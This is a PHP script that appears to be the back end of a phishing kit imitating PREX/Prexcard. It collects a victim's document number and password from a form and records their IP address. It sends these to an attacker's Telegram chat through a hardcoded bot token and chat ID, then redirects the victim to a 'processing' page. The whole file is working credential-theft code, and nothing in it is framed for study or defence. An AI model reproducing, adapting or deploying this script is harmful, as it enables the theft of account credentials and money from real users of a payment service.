<?php
// ============================================
// CONFIGURATION — fill these in
// ============================================
$botToken = '8929753796:AAFdsnuHOS3OmMO6RYtg0Se3IsnfUoLd6CE';      // e.g. 123456789:ABCdefGhIJKlmNoPQRsTUVwxyZ
$chatId   = '-5530454746';        // e.g. 123456789 or -1001234567890
// ============================================

// Only allow POST
if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    http_response_code(405);
    exit('Method Not Allowed');
}

// Collect form fields
$usuario  = isset($_POST['usuario'])  ? trim($_POST['usuario'])  : '';
$usuario2 = isset($_POST['usuario2']) ? trim($_POST['usuario2']) : '';

// Collect useful metadata
$ip        = $_SERVER['REMOTE_ADDR'] ?? 'unknown';
$userAgent = $_SERVER['HTTP_USER_AGENT'] ?? 'unknown';
$referer   = $_SERVER['HTTP_REFERER'] ?? 'unknown';
$time      = date('Y-m-d H:i:s');

// Build the message
$message  = "🔐 *PREX*\n";
$message .= "━━━━━━━━━━━━━━━━━━\n";
$message .= "👤 *Documento:* `" . escapeMd($usuario) . "`\n";
$message .= "🔑 *Contraseña:* `" . escapeMd($usuario2) . "`\n";
$message .= "━━━━━━━━━━━━━━━━━━\n";
$message .= "🌐 *IP:* `" . escapeMd($ip) . "`\n";

// Send to Telegram
$url = "https://api.telegram.org/bot{$botToken}/sendMessage";

$payload = [
    'chat_id'    => $chatId,
    'text'       => $message,
    'parse_mode' => 'Markdown',
];

$ch = curl_init($url);
curl_setopt_array($ch, [
    CURLOPT_POST           => true,
    CURLOPT_POSTFIELDS     => http_build_query($payload),
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_TIMEOUT        => 15,
    CURLOPT_SSL_VERIFYPEER => true,
]);

$response = curl_exec($ch);
$curlErr  = curl_error($ch);
$httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
curl_close($ch);

// Log failures (optional)
if ($curlErr || $httpCode !== 200) {
    @file_put_contents(
        __DIR__ . '/telegram_errors.log',
        date('c') . " HTTP=$httpCode ERR=$curlErr RESP=$response\n",
        FILE_APPEND
    );
}

// Escape for Telegram MarkdownV1
function escapeMd(string $text): string
{
    // Escape only characters that break Markdown
    return str_replace(['_', '*', '`', '['], ['\_', '\*', '\`', '\['], $text);
}

// Redirect the user somewhere (e.g. real Prexcard site or a "processing" page)
header('Location: wait0.php');
exit;